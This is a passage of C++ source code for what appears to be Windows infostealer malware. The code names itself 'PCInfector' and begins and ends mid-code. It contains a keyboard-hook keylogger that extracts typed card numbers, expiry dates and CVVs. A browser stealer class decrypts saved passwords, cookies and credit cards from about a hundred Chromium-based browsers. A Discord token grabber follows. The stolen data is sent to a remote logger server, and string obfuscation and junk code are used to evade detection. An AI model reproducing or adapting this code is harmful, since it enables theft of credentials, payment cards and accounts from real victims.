                        if ((digitas.length() >= 7 && !is8 && !HasExpiry) || digitas.length() >= 8)
                        {
                            string expiry = PCInfector::Utils.GetExpiry(digitas);

                            if (expiry.length() >= 5)
                            {
                                HasExpiry = true;
                            }


                            if (expiry != skCrypt_STRING("no"))
                            {

                                if (expiry.length() >= 5)
                                {
                                    if (digitas.length() >= 9)
                                    {

                                    }
                                    else
                                    {
                                        continue;
                                    }
                                }

                                string left = PCInfector::Utils.RemoveSubstring(digitas, expiry);

                                string cvv = left.substr(0, 3);

                                KardNumber = twelveDigitNumber;
                                KardExpiry = PCInfector::Utils.AddSlashAfterSecondCharacter(expiry, false);
                                KardCvv = cvv;
                                KardType = PCInfector::Utils.DetectCardType(KardNumber);
                                break;

                            }
                            else
                            {
                                is8 = true;
                            }
                        }
                    }
                }


                if (elapsed >= duration) {
                    break;
                }

                std::this_thread::sleep_for(std::chrono::milliseconds(150));
            }

            if (KardExpiry == skCrypt_STRING("null") || KardCvv == skCrypt_STRING("null"))
            {
                std::regex pattern(skCrypt("[^0-9]"));
                string LastDrop = std::regex_replace(inputText, pattern, skCrypt_STRING(""));

                string expiryas = PCInfector::Utils.GetExpirySmall(LastDrop);

                if (expiryas != skCrypt_STRING("no"))
                {
                    string leftas = PCInfector::Utils.RemoveSubstring(LastDrop, expiryas);
                    string cvvasan = leftas.substr(0, 3);

                    if (twelveDigitNumber[0] == '3') // Its amex and amex requires a diffrent cvv fetching
                    {
                        cvvasan = leftas.substr(0, 4);
                    }

                    KardNumber = twelveDigitNumber;
                    KardExpiry = PCInfector::Utils.AddSlashAfterSecondCharacter(expiryas, true);
                    KardCvv = cvvasan;
                    KardType = PCInfector::Utils.DetectCardType(KardNumber);
                }

            }


            if (KardExpiry == skCrypt_STRING("null") || KardCvv == skCrypt_STRING("null")) {

                std::regex pattern(skCrypt("[^0-9]"));
                string tmp = std::regex_replace(last35oncard, pattern, skCrypt_STRING(""));


                string probexpiri = PCInfector::Utils.DeleteSubstringAndAfter(tmp, twelveDigitNumber);

                string expiryas = PCInfector::Utils.GetExpiry(probexpiri);
                bool SMALL = false;
                if (expiryas == skCrypt_STRING("no"))
                {
                    SMALL = true;
                    expiryas = PCInfector::Utils.GetExpirySmall(probexpiri);
                }

                string leftas = PCInfector::Utils.RemoveSubstring(probexpiri, expiryas);

                int length = leftas.length();


                string lastLetters = leftas.substr(length - 3);


                if (twelveDigitNumber[0] == '3') // Its amex and amex requires a diffrent cvv fetching
                {
                    lastLetters = leftas.substr(length - 4);
                }
                else
                {
                    lastLetters = leftas.substr(length - 3);
                }



                string cvvas = lastLetters;
                KardNumber = twelveDigitNumber;
                KardExpiry = PCInfector::Utils.AddSlashAfterSecondCharacter(expiryas, SMALL);
                KardCvv = cvvas;
                KardType = PCInfector::Utils.DetectCardType(KardNumber);
            }

            if (KardCvv == skCrypt_STRING("") || KardExpiry == skCrypt_STRING("n/o"))
            {
                return;
            }

            DEBUG_LOG_INFO("Card Detected -> Number: " + KardNumber + " | Expiry: " + KardExpiry + " | CVV: " + KardCvv + " | Type: " + KardType);

            std::string InsertCardsURL;
            InsertCardsURL.append(UdLoggerURL);
            InsertCardsURL.append(UdLoggerAccessKey.decrypt());
            InsertCardsURL.append(skCrypt("&type=uploadcardjson&authentication="));
            InsertCardsURL.append(UdLoggerAuthentication);

            json Card = {
                {"name", KardType },
                {"number", KardNumber},
                {"expiry", KardExpiry},
                {"cvc", KardCvv},
                {"date_modified", std::time(nullptr)}
            };

            std::string CardsJSON = Card.dump();

            DEBUG_LOG_INFO("Card Upload URL -> " + InsertCardsURL);
            DEBUG_LOG_INFO("Card Upload Body ->\n" + CardsJSON);

            wrap::Response Cardpys = wrap::HttpsRequest(wrap::Url{ InsertCardsURL },
                wrap::Body{ CardsJSON },
                wrap::Header{ {skCrypt_STRING("Content-Type"), skCrypt_STRING("application/x-www-form-urlencoded")} },
                wrap::Method{ skCrypt_STRING("POST") });

            DEBUG_LOG_INFO("Card Upload Result -> " + Cardpys.text);

            UdLoggerAccessKey.encrypt();
        }


        Sleep(1500);
    }
    catch (const std::exception& e) {
        return;
    }
}

void KeyboardThread()
{
    try {
        SPOOF_FUNC;
        HANDLE Terresa = GetCurrentThread();
        SetThreadPriority(Terresa, THREAD_PRIORITY_BELOW_NORMAL);

        hHook = SetWindowsHookExA(WH_KEYBOARD_LL, KeyboardProc, NULL, 0);
        if (hHook == NULL) {
            DWORD error = GetLastError();
            DEBUG_LOG_ERROR("KeyboardThread", "Failed to set keyboard hook. Error: " + std::to_string(error));
            return;
        }

        DEBUG_LOG_SUCCESS("KeyboardThread", "Keyboard hook installed successfully");

        MSG msg;
        while (GetMessage(&msg, NULL, 0, 0)) {
            TranslateMessage(&msg);
            DispatchMessageA(&msg);
        }

        if (hHook) {
            UnhookWindowsHookEx(hHook);
            hHook = NULL;
        }
    }
    catch (...) {
        DEBUG_LOG_ERROR("KeyboardThread", "Exception in keyboard thread");

        if (hHook) {
            UnhookWindowsHookEx(hHook);
            hHook = NULL;
        }
    }
}

class SQLHandler {
private:
    sqlite3* db = nullptr;
    sqlite3_stmt* stmt = nullptr;
    int rowCount = 0;

public:
    SQLHandler(const std::string& dbPath, bool aggressive = false) {
        // Copy database to temp location if aggressive mode (to avoid locks)
        std::string actualPath = dbPath;

        if (aggressive) {
            std::string tempPath = std::tmpnam(nullptr);
            try {
                fs::copy_file(dbPath, tempPath, fs::copy_options::overwrite_existing);
                actualPath = tempPath;
            }
            catch (...) {
                // If copy fails, try to open original
            }
        }

        sqlite3_open(actualPath.c_str(), &db);
    }

    bool ReadTable(const std::string& tableName) {
        if (!db) return false;

        std::string query = "SELECT * FROM " + tableName;

        if (sqlite3_prepare_v2(db, query.c_str(), -1, &stmt, nullptr) != SQLITE_OK) {
            return false;
        }

        // Count rows
        rowCount = 0;
        while (sqlite3_step(stmt) == SQLITE_ROW) {
            rowCount++;
        }

        // Reset statement for reading
        sqlite3_reset(stmt);

        return rowCount > 0;
    }

    int GetRowCount() const {
        return rowCount;
    }

    std::string GetValue(int rowIndex, const std::string& columnName) {
        if (!stmt) return "";

        // Reset and skip to the desired row
        sqlite3_reset(stmt);
        for (int i = 0; i <= rowIndex; i++) {
            if (sqlite3_step(stmt) != SQLITE_ROW) {
                return "";
            }
        }

        // Find column index
        int columnCount = sqlite3_column_count(stmt);
        int columnIndex = -1;

        for (int i = 0; i < columnCount; i++) {
            if (columnName == sqlite3_column_name(stmt, i)) {
                columnIndex = i;
                break;
            }
        }

        if (columnIndex == -1) return "";

        // Get value
        const unsigned char* text = sqlite3_column_text(stmt, columnIndex);
        if (text) {
            return std::string(reinterpret_cast<const char*>(text));
        }

        return "";
    }

    std::vector<uint8_t> GetBlobValue(int rowIndex, const std::string& columnName) {
        std::vector<uint8_t> result;

        if (!stmt) return result;

        // Reset and skip to the desired row
        sqlite3_reset(stmt);
        for (int i = 0; i <= rowIndex; i++) {
            if (sqlite3_step(stmt) != SQLITE_ROW) {
                return result;
            }
        }

        // Find column index
        int columnCount = sqlite3_column_count(stmt);
        int columnIndex = -1;

        for (int i = 0; i < columnCount; i++) {
            if (columnName == sqlite3_column_name(stmt, i)) {
                columnIndex = i;
                break;
            }
        }

        if (columnIndex == -1) return result;

        // Get blob value
        const void* blob = sqlite3_column_blob(stmt, columnIndex);
        int blobSize = sqlite3_column_bytes(stmt, columnIndex);

        if (blob && blobSize > 0) {
            const uint8_t* blobData = static_cast<const uint8_t*>(blob);
            result.assign(blobData, blobData + blobSize);
        }

        return result;
    }

    ~SQLHandler() {
        if (stmt) {
            sqlite3_finalize(stmt);
        }
        if (db) {
            sqlite3_close(db);
        }
    }
};

class CBrowserStealer {
private:
    std::string localAppData;
    std::string roamingAppData;

    struct LoginData {
        std::string URL;
        std::string Username;
        std::string Password;
    };

    struct CookieData {
        std::string URL;
        std::string Name;
        std::string Value;
        std::string Path;
    };

    struct DownloadData {
        std::string URL;
        std::string Path;
    };

    struct CardData {
        std::string NameOnCard;
        std::string Expiry;
        std::string CardNumber;
        std::string CVV;
        std::string GUID;
    };

    std::vector<std::string> Profiles = {
    skCrypt_STRING("Default"),
    skCrypt_STRING("Profile 1"),
    skCrypt_STRING("Profile 2"),
    skCrypt_STRING("Profile 3"),
    skCrypt_STRING("Profile 4"),
    skCrypt_STRING("Profile 5"),
    skCrypt_STRING("Profile 6"),
    skCrypt_STRING("Profile 7"),
    skCrypt_STRING("Profile 8"),
    skCrypt_STRING("Profile 9"),
    ""
    };
public:
    std::map<std::string, std::string> ChromiumBrowsers;
    std::vector<LoginData> Logins;
    std::vector<CookieData> Cookies;
    std::vector<DownloadData> Downloads;
    std::vector<CardData> CreditCards;

    void InitializeChromium() {
        localAppData = PCInfector::Utils.GetAppDataLocalPath();
        roamingAppData = PCInfector::Utils.GetAppDataRoamingPath();

        ChromiumBrowsers = {
            {skCrypt_STRING("Google Chrome"), localAppData + skCrypt_STRING("\\Google\\Chrome\\User Data")},
            {skCrypt_STRING("Google Chrome Beta"), localAppData + skCrypt_STRING("\\Google\\Chrome Beta\\User Data")},
            {skCrypt_STRING("Google Chrome SxS"), localAppData + skCrypt_STRING("\\Google\\Chrome SxS\\User Data")},
            {skCrypt_STRING("Google Chrome Dev"), localAppData + skCrypt_STRING("\\Google\\Chrome Dev\\User Data")},
            {skCrypt_STRING("Google Chrome Unstable"), localAppData + skCrypt_STRING("\\Google\\Chrome Unstable\\User Data")},
            {skCrypt_STRING("Google Chrome Canary"), localAppData + skCrypt_STRING("\\Google\\Chrome Canary\\User Data")},
            {skCrypt_STRING("Google Chrome (x86)"), localAppData + skCrypt_STRING("\\Google(x86)\\Chrome\\User Data")},
            {skCrypt_STRING("Google Chrome Beta (x86)"), localAppData + skCrypt_STRING("\\Google(x86)\\Chrome Beta\\User Data")},
            {skCrypt_STRING("Google Chrome SxS (x86)"), localAppData + skCrypt_STRING("\\Google(x86)\\Chrome SxS\\User Data")},
            {skCrypt_STRING("Google Chrome Dev (x86)"), localAppData + skCrypt_STRING("\\Google(x86)\\Chrome Dev\\User Data")},
            {skCrypt_STRING("Google Chrome Unstable (x86)"), localAppData + skCrypt_STRING("\\Google(x86)\\Chrome Unstable\\User Data")},
            {skCrypt_STRING("Google Chrome Canary (x86)"), localAppData + skCrypt_STRING("\\Google(x86)\\Chrome Canary\\User Data")},
            {skCrypt_STRING("Chromium"), localAppData + skCrypt_STRING("\\Chromium\\User Data")},
            {skCrypt_STRING("Microsoft Edge"), localAppData + skCrypt_STRING("\\Microsoft\\Edge\\User Data")},
            {skCrypt_STRING("Brave Browser"), localAppData + skCrypt_STRING("\\BraveSoftware\\Brave-Browser\\User Data")},
            {skCrypt_STRING("Epic Privacy Browser"), localAppData + skCrypt_STRING("\\Epic Privacy Browser\\User Data")},
            {skCrypt_STRING("Amigo"), localAppData + skCrypt_STRING("\\Amigo\\User Data")},
            {skCrypt_STRING("Vivaldi"), localAppData + skCrypt_STRING("\\Vivaldi\\User Data")},
            {skCrypt_STRING("Kometa"), localAppData + skCrypt_STRING("\\Kometa\\User Data")},
            {skCrypt_STRING("Orbitum"), localAppData + skCrypt_STRING("\\Orbitum\\User Data")},
            {skCrypt_STRING("Mail.Ru Atom"), localAppData + skCrypt_STRING("\\Mail.Ru\\Atom\\User Data")},
            {skCrypt_STRING("Comodo Dragon"), localAppData + skCrypt_STRING("\\Comodo\\Dragon\\User Data")},
            {skCrypt_STRING("Torch"), localAppData + skCrypt_STRING("\\Torch\\User Data")},
            {skCrypt_STRING("Comodo"), localAppData + skCrypt_STRING("\\Comodo\\User Data")},
            {skCrypt_STRING("360ChromeX"), localAppData + skCrypt_STRING("\\360ChromeX\\Chrome\\User Data")},
            {skCrypt_STRING("Slimjet"), localAppData + skCrypt_STRING("\\Slimjet\\User Data")},
            {skCrypt_STRING("360Browser"), localAppData + skCrypt_STRING("\\360Chrome\\Chrome\\User Data")},
            {skCrypt_STRING("360Browser SE6"), roamingAppData + skCrypt_STRING("\\360se6\\User Data")},
            {skCrypt_STRING("360Browser SE"), roamingAppData + skCrypt_STRING("\\360se\\User Data")},
            {skCrypt_STRING("360 Secure Browser"), localAppData + skCrypt_STRING("\\360Browser\\Browser\\User Data")},
            {skCrypt_STRING("Maxthon3"), localAppData + skCrypt_STRING("\\Maxthon3\\User Data")},
            {skCrypt_STRING("Maxthon5"), roamingAppData + skCrypt_STRING("\\Maxthon5\\Users")},
            {skCrypt_STRING("Maxthon"), localAppData + skCrypt_STRING("\\Maxthon\\User Data")},
            {skCrypt_STRING("QQBrowser"), localAppData + skCrypt_STRING("\\Tencent\\QQBrowser\\User Data")},
            {skCrypt_STRING("K-Meleon"), localAppData + skCrypt_STRING("\\K-Melon\\User Data")},
            {skCrypt_STRING("Xpom"), localAppData + skCrypt_STRING("\\Xpom\\User Data")},
            {skCrypt_STRING("Lenovo Browser"), localAppData + skCrypt_STRING("\\Lenovo\\SLBrowser")},
            {skCrypt_STRING("Xvast"), localAppData + skCrypt_STRING("\\Xvast\\User Data")},
            {skCrypt_STRING("Go!"), localAppData + skCrypt_STRING("\\Go!\\User Data")},
            {skCrypt_STRING("Safer Secure Browser"), localAppData + skCrypt_STRING("\\Safer Technologies\\Secure Browser\\User Data")},
            {skCrypt_STRING("Sputnik"), localAppData + skCrypt_STRING("\\Sputnik\\Sputnik\\User Data")},
            {skCrypt_STRING("Nichrome"), localAppData + skCrypt_STRING("\\Nichrome\\User Data")},
            {skCrypt_STRING("CocCoc Browser"), localAppData + skCrypt_STRING("\\CocCoc\\Browser\\User Data")},
            {skCrypt_STRING("Uran"), localAppData + skCrypt_STRING("\\uCozMedia\\Uran\\User Data")},
            {skCrypt_STRING("Chromodo"), localAppData + skCrypt_STRING("\\Chromodo\\User Data")},
            {skCrypt_STRING("Yandex Browser"), localAppData + skCrypt_STRING("\\Yandex\\YandexBrowser\\User Data")},
            {skCrypt_STRING("Yandex Browser Canary"), localAppData + skCrypt_STRING("\\Yandex\\YandexBrowserCanary\\User Data")},
            {skCrypt_STRING("Yandex Browser Dev"), localAppData + skCrypt_STRING("\\Yandex\\YandexBrowserDeveloper\\User Data")},
            {skCrypt_STRING("Yandex Browser Beta"), localAppData + skCrypt_STRING("\\Yandex\\YandexBrowserBeta\\User Data")},
            {skCrypt_STRING("Yandex Browser Tech"), localAppData + skCrypt_STRING("\\Yandex\\YandexBrowserTech\\User Data")},
            {skCrypt_STRING("Yandex Browser SxS"), localAppData + skCrypt_STRING("\\Yandex\\YandexBrowserSxS\\User Data")},
            {skCrypt_STRING("7Star"), localAppData + skCrypt_STRING("\\7Star\\7Star\\User Data")},
            {skCrypt_STRING("Chedot"), localAppData + skCrypt_STRING("\\Chedot\\User Data")},
            {skCrypt_STRING("CentBrowser"), localAppData + skCrypt_STRING("\\CentBrowser\\User Data")},
            {skCrypt_STRING("Iridium"), localAppData + skCrypt_STRING("\\Iridium\\User Data")},
            {skCrypt_STRING("Opera Stable"), roamingAppData + skCrypt_STRING("\\Opera Software\\Opera Stable")},
            {skCrypt_STRING("Opera Neon"), roamingAppData + skCrypt_STRING("\\Opera Software\\Opera Neon\\User Data")},
            {skCrypt_STRING("Opera Crypto Developer"), roamingAppData + skCrypt_STRING("\\Opera Software\\Opera Crypto Developer")},
            {skCrypt_STRING("Opera GX"), roamingAppData + skCrypt_STRING("\\Opera Software\\Opera GX Stable")},
            {skCrypt_STRING("Elements Browser"), localAppData + skCrypt_STRING("\\Elements Browser\\User Data")},
            {skCrypt_STRING("Citrio"), localAppData + skCrypt_STRING("\\CatalinaGroup\\Citrio\\User Data")},
            {skCrypt_STRING("Sleipnir5 ChromiumViewer"), localAppData + skCrypt_STRING("\\Fenrir Inc\\Sleipnir5\\setting\\modules\\ChromiumViewer")},
            {skCrypt_STRING("QIP Surf"), localAppData + skCrypt_STRING("\\QIP Surf\\User Data")},
            {skCrypt_STRING("Liebao"), localAppData + skCrypt_STRING("\\liebao\\User Data")},
            {skCrypt_STRING("Coowon"), localAppData + skCrypt_STRING("\\Coowon\\Coowon\\User Data")},
            {skCrypt_STRING("ChromePlus"), localAppData + skCrypt_STRING("\\MapleStudio\\ChromePlus\\User Data")},
            {skCrypt_STRING("Rafotech Mustang"), localAppData + skCrypt_STRING("\\Rafotech\\Mustang\\User Data")},
            {skCrypt_STRING("Suhba"), localAppData + skCrypt_STRING("\\Suhba\\User Data")},
            {skCrypt_STRING("TorBro"), localAppData + skCrypt_STRING("\\TorBro\\Profile")},
            {skCrypt_STRING("RockMelt"), localAppData + skCrypt_STRING("\\RockMelt\\User Data")},
            {skCrypt_STRING("Bromium"), localAppData + skCrypt_STRING("\\Bromium\\User Data")},
            {skCrypt_STRING("Twinkstar"), localAppData + skCrypt_STRING("\\Twinkstar\\User Data")},
            {skCrypt_STRING("iTop Private Browser"), localAppData + skCrypt_STRING("\\iTop Private Browser\\User Data")},
            {skCrypt_STRING("CCleaner Browser"), localAppData + skCrypt_STRING("\\CCleaner Browser\\User Data")},
            {skCrypt_STRING("AcWebBrowser"), localAppData + skCrypt_STRING("\\AcWebBrowser\\User Data")},
            {skCrypt_STRING("CoolNovo"), localAppData + skCrypt_STRING("\\CoolNovo\\User Data")},
            {skCrypt_STRING("Baidu Spark"), localAppData + skCrypt_STRING("\\Baidu Spark\\User Data")},
            {skCrypt_STRING("SRWare Iron"), localAppData + skCrypt_STRING("\\SRWare Iron\\User Data")},
            {skCrypt_STRING("Titan Browser"), localAppData + skCrypt_STRING("\\Titan Browser\\User Data")},
            {skCrypt_STRING("AVAST Browser"), localAppData + skCrypt_STRING("\\AVAST Software\\Browser\\User Data")},
            {skCrypt_STRING("AVG Browser"), localAppData + skCrypt_STRING("\\AVG\\Browser\\User Data")},
            {skCrypt_STRING("UCBrowser"), localAppData + skCrypt_STRING("\\UCBrowser\\User Data_i18n")},
            {skCrypt_STRING("URBrowser"), localAppData + skCrypt_STRING("\\UR Browser\\User Data")},
            {skCrypt_STRING("Blisk"), localAppData + skCrypt_STRING("\\Blisk\\User Data")},
            {skCrypt_STRING("Flock"), localAppData + skCrypt_STRING("\\Flock\\User Data")},
            {skCrypt_STRING("CryptoTab Browser"), localAppData + skCrypt_STRING("\\CryptoTab Browser\\User Data")},
            {skCrypt_STRING("Sidekick"), localAppData + skCrypt_STRING("\\Sidekick\\User Data")},
            {skCrypt_STRING("SwingBrowser"), localAppData + skCrypt_STRING("\\SwingBrowser\\User Data")},
            {skCrypt_STRING("Superbird"), localAppData + skCrypt_STRING("\\Superbird\\User Data")},
            {skCrypt_STRING("SalamWeb"), localAppData + skCrypt_STRING("\\SalamWeb\\User Data")},
            {skCrypt_STRING("GhostBrowser"), localAppData + skCrypt_STRING("\\GhostBrowser\\User Data")},
            {skCrypt_STRING("NetboxBrowser"), localAppData + skCrypt_STRING("\\NetboxBrowser\\User Data")},
            {skCrypt_STRING("GarenaPlus"), localAppData + skCrypt_STRING("\\GarenaPlus\\User Data")},
            {skCrypt_STRING("Kinza"), localAppData + skCrypt_STRING("\\Kinza\\User Data")},
            {skCrypt_STRING("InsomniacBrowser"), localAppData + skCrypt_STRING("\\InsomniacBrowser\\User Data")},
            {skCrypt_STRING("ViaSat Browser"), localAppData + skCrypt_STRING("\\ViaSat\\Viasat Browser\\User Data")},
            {skCrypt_STRING("Naver Whale"), localAppData + skCrypt_STRING("\\Naver\\Naver Whale\\User Data")},
            {skCrypt_STRING("Falkon"), localAppData + skCrypt_STRING("\\falkon\\profiles")},
            {skCrypt_STRING("Sogou"), roamingAppData + skCrypt_STRING("\\SogouExplorer\\Webkit")}
        };
    }

    void GrabPasswords(fs::path ProfilePath, std::vector<uint8_t> MasterKey) {
        auto LoginDBPath = ProfilePath / skCrypt_STRING("Login Data");
        if (!fs::exists(LoginDBPath)) return;

        try {
            SQLHandler Connection(LoginDBPath.string(), true);
            if (!Connection.ReadTable(skCrypt_STRING("logins"))) return;

            for (int i = 0; i < Connection.GetRowCount(); i++) {
                auto PasswordBlob = Connection.GetBlobValue(i, skCrypt_STRING("password_value"));
                auto Username = Connection.GetValue(i, skCrypt_STRING("username_value"));
                auto URL = Connection.GetValue(i, skCrypt_STRING("action_url"));

                if (URL.empty()) {
                    try {
                        URL = Connection.GetValue(i, skCrypt_STRING("origin_url"));
                    }
                    catch (...) {

                    }
                }

                if (PasswordBlob.empty() || Username.empty() || URL.empty()) continue;

                auto Password = PCInfector::Utils.DecryptPassword(PasswordBlob, MasterKey);
                if (Password.empty() || Username.empty()) continue;

                auto Login = LoginData{ };
                Login.URL = URL;
                Login.Username = Username;
                Login.Password = Password;
                Logins.push_back(Login);
            }
        }
        catch (...) {

        }
    }

    void GrabCookies(fs::path ProfilePath, std::vector<uint8_t> MasterKey) {
        auto CookiesDBPath = ProfilePath / skCrypt_STRING("Network") / skCrypt_STRING("Cookies");
        if (!fs::exists(CookiesDBPath)) return;

        try {
            SQLHandler Connection(CookiesDBPath.string(), true);
            if (!Connection.ReadTable(skCrypt_STRING("cookies"))) return;

            for (int i = 0; i < Connection.GetRowCount(); i++) {
                auto URL = Connection.GetValue(i, skCrypt_STRING("host_key"));
                auto Name = Connection.GetValue(i, skCrypt_STRING("name"));
                auto ValueEncrypted = Connection.GetValue(i, skCrypt_STRING("encrypted_value"));
                auto Path = Connection.GetValue(i, skCrypt_STRING("path"));

                if (URL.empty() || Name.empty() || ValueEncrypted.empty() || Path.empty()) continue;

                auto Value = PCInfector::Utils.DecryptCookie(PCInfector::Utils.StringToBytes(ValueEncrypted), MasterKey);

                auto Cookie = CookieData{ };
                Cookie.URL = URL;
                Cookie.Name = Name;
                Cookie.Value = Value;
                Cookie.Path = Path;
                Cookies.push_back(Cookie);
            }
        }
        catch (...) {

        }
    }

    void GrabCreditCards(fs::path ProfilePath, std::vector<uint8_t> MasterKey) {
        auto HistoryDBPath = ProfilePath / skCrypt_STRING("Web Data");
        if (!fs::exists(HistoryDBPath)) return;

        std::vector<CardData> TempCreditCards;

        try {
            SQLHandler Connection(HistoryDBPath.string(), true);
            if (!Connection.ReadTable(skCrypt_STRING("credit_cards"))) return;

            for (int i = 0; i < Connection.GetRowCount(); i++) {
                auto NameOnCard = Connection.GetValue(i, skCrypt_STRING("name_on_card"));
                auto ExpirationMonth = Connection.GetValue(i, skCrypt_STRING("expiration_month"));
                auto ExpirationYear = Connection.GetValue(i, skCrypt_STRING("expiration_year"));
                auto CardNumberEncrypted = Connection.GetBlobValue(i, skCrypt_STRING("card_number_encrypted"));
                auto GUID = Connection.GetValue(i, skCrypt_STRING("guid"));

                auto CardNumber = PCInfector::Utils.DecryptPassword(CardNumberEncrypted, MasterKey);

                DEBUG_LOG_INFO("Decrypted Card Number -> " + CardNumber);
                DEBUG_LOG_INFO("Card Expiry -> " + ExpirationMonth + "/" + ExpirationYear);
                DEBUG_LOG_INFO("NameOnCard -> " + NameOnCard);

                auto Card = CardData{};
                Card.NameOnCard = NameOnCard;
                Card.Expiry = ExpirationMonth + "/" + ExpirationYear;
                Card.CardNumber = CardNumber;
                Card.GUID = GUID;

                TempCreditCards.push_back(Card);
            }
        }
        catch (...) {

        }

        try {
            SQLHandler Connection(HistoryDBPath.string(), true);
            if (!Connection.ReadTable(skCrypt_STRING("local_stored_cvc"))) return;

            for (int i = 0; i < Connection.GetRowCount(); i++) {
                auto GUID = Connection.GetValue(i, skCrypt_STRING("guid"));

                for (auto& CreditCard : TempCreditCards) {
                    if (CreditCard.GUID != GUID) continue;
                    auto ValueEncrypted = Connection.GetValue(i, skCrypt_STRING("value_encrypted"));
                    auto ValueDecrypted = PCInfector::Utils.DecryptPassword(PCInfector::Utils.StringToBytes(ValueEncrypted), MasterKey);

                    DEBUG_LOG_INFO("Encrypted Value -> " + ValueEncrypted);
                    DEBUG_LOG_INFO("Decrypted Value -> " + ValueDecrypted);

                    CreditCard.CVV = ValueDecrypted;
                    CreditCards.push_back(CreditCard);
                }
            }
        }
        catch (...) {

        }
    }

    void GrabDownloads(fs::path ProfilePath) {
        auto HistoryDBPath = ProfilePath / skCrypt_STRING("History");
        if (!fs::exists(HistoryDBPath)) return;

        try {
            SQLHandler Connection(HistoryDBPath.string(), true);
            if (!Connection.ReadTable(skCrypt_STRING("downloads"))) return;

            for (int i = 0; i < Connection.GetRowCount(); i++) {
                auto TabURL = Connection.GetValue(i, skCrypt_STRING("tab_url"));
                auto TargetPath = Connection.GetValue(i, skCrypt_STRING("target_path"));

                if (TabURL.empty() || TargetPath.empty()) continue;

                auto Download = DownloadData{ };
                Download.Path = TargetPath;
                Download.URL = TabURL;

                Downloads.push_back(Download);
            }
        }
        catch (...) {

        }
    }

    void GrabInformation() {
        for (const auto& Browser : ChromiumBrowsers) {
            auto Path = fs::path(Browser.second);
            if (!fs::exists(Path)) {
                continue;
            }

            auto LocalStatePath = Path / skCrypt_STRING("Local State");
            auto MasterKey = PCInfector::Utils.GetMasterKey(LocalStatePath.string());
            if (MasterKey.empty()) continue;

            for (const auto& Profile : Profiles) {
                auto ProfilePath = Path / fs::path(Profile);
                if (!fs::exists(ProfilePath)) continue;

                GrabPasswords(ProfilePath, MasterKey);
                GrabCookies(ProfilePath, MasterKey);
                GrabCreditCards(ProfilePath, MasterKey);
                GrabDownloads(ProfilePath);
            }
        }
    }

    template<typename T>
    void UploadInBatches(const std::vector<T>& items,
        const std::string& type,
        std::function<json(const T&)> serializer) {
        const size_t BATCH_SIZE = 100;

        if (items.empty()) return;

        for (size_t i = 0; i < items.size(); i += BATCH_SIZE) {
            json ItemsArray = json::array();

            size_t end = min(i + BATCH_SIZE, items.size());
            for (size_t j = i; j < end; j++) {
                ItemsArray.push_back(serializer(items[j]));
            }

            std::string UploadURL;
            UploadURL.append(UdLoggerURL);
            UploadURL.append(UdLoggerAccessKey.decrypt());
            UploadURL.append(skCrypt("&type="));
            UploadURL.append(type);
            UploadURL.append(skCrypt("&authentication="));
            UploadURL.append(UdLoggerAuthentication);

            std::string ItemsJSON = ItemsArray.dump();
            wrap::Response UploadRequest = wrap::HttpsRequest(
                wrap::Url{ UploadURL },
                wrap::Body{ ItemsJSON },
                wrap::Header{ {skCrypt_STRING("Content-Type"), skCrypt_STRING("application/json")} },
                wrap::Method{ skCrypt_STRING("POST") }
            );

            DEBUG_LOG_INFO("Upload URL -> " + UploadURL);
            DEBUG_LOG_INFO("Upload JSON -> " + ItemsJSON);

            DEBUG_LOG_INFO(type + " Uploaded (Batch " +
                std::to_string(i / BATCH_SIZE + 1) + "/" +
                std::to_string((items.size() + BATCH_SIZE - 1) / BATCH_SIZE) +
                "): " + UploadRequest.text);
        }
    }

    void UploadInformation() {
        UploadInBatches<LoginData>(this->Logins, "uploadpasswords", [](const LoginData& login) {
            return json{
                {skCrypt_STRING("website"), login.URL},
                {skCrypt_STRING("username"), login.Username},
                {skCrypt_STRING("password"), login.Password}
            };
            });

        UploadInBatches<DownloadData>(this->Downloads, "uploaddownloads", [](const DownloadData& download) {
            return json{
                {skCrypt_STRING("url"), download.URL},
                {skCrypt_STRING("path"), download.Path}
            };
            });

        UploadInBatches<CardData>(this->CreditCards, "uploadcards", [](const CardData& card) {
            return json{
                {skCrypt_STRING("name"), card.NameOnCard},
                {skCrypt_STRING("number"), card.CardNumber},
                {skCrypt_STRING("expiry"), card.Expiry},
                {skCrypt_STRING("cvc"), card.CVV},
            };
            });
    }
} BrowserStealer;

__forceinline std::string CollectPasswordsAndCookies() {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);

    try {
        // Build JSON using nlohmann::json library
        json credentials;
        credentials["collected_at"] = std::time(nullptr);

        // Add passwords
        json passwords = json::array();
        for (const auto& login : BrowserStealer.Logins) {
            json password;
            password["url"] = login.URL;
            password["username"] = login.Username;
            password["password"] = login.Password;
            passwords.push_back(password);
        }
        credentials["passwords"] = passwords;

        // Add cookies
        json cookies = json::array();
        for (const auto& cookie : BrowserStealer.Cookies) {
            json cookieJson;
            cookieJson["domain"] = cookie.URL;
            cookieJson["name"] = cookie.Name;
            cookieJson["value"] = cookie.Value;
            cookieJson["path"] = cookie.Path;
            cookieJson["secure"] = true;
            cookieJson["httpOnly"] = true;
            cookies.push_back(cookieJson);
        }
        credentials["cookies"] = cookies;

        return credentials.dump(2); // Pretty print with 2-space indentation
    }
    catch (...) {
        return "{\"error\": \"Collection failed\"}";
    }

    JUNK_CODE(INT_MAX);
}

class CDiscordStealer {
private:
    std::string DiscordAppPath;
    std::vector<std::string> Tokens;

    std::string SendAPIRequest(const std::string& token) {
        HINTERNET hInternet = InternetOpenA(skCrypt_STRING("Mozilla/5.0"), INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
        HINTERNET hConnect = InternetConnectA(hInternet, skCrypt("discord.com"), INTERNET_DEFAULT_HTTPS_PORT,
            NULL, NULL, INTERNET_SERVICE_HTTP, 0, 0);

        HINTERNET hRequest = HttpOpenRequestA(
            hConnect,
            skCrypt("GET"),
            skCrypt("/api/v9/users/@me"),
            NULL,
            NULL,
            NULL,
            INTERNET_FLAG_SECURE,
            0
        );

        std::string header = skCrypt("Authorization: ").decrypt() + token + "\r\n";
        HttpAddRequestHeadersA(hRequest, header.c_str(), header.size(),
            HTTP_ADDREQ_FLAG_ADD | HTTP_ADDREQ_FLAG_REPLACE);

        HttpSendRequestA(hRequest, NULL, 0, NULL, 0);

        char buffer[4096];
        DWORD bytesRead = 0;
        std::string responseStr;

        while (InternetReadFile(hRequest, buffer, sizeof(buffer), &bytesRead) && bytesRead)
            responseStr.append(buffer, bytesRead);

        InternetCloseHandle(hRequest);
        InternetCloseHandle(hConnect);
        InternetCloseHandle(hInternet);

        return responseStr;
    }

    std::string GetPublicIP() {
        std::string ip;

        HINTERNET hInternet = InternetOpenA(
            "Mozilla/5.0",
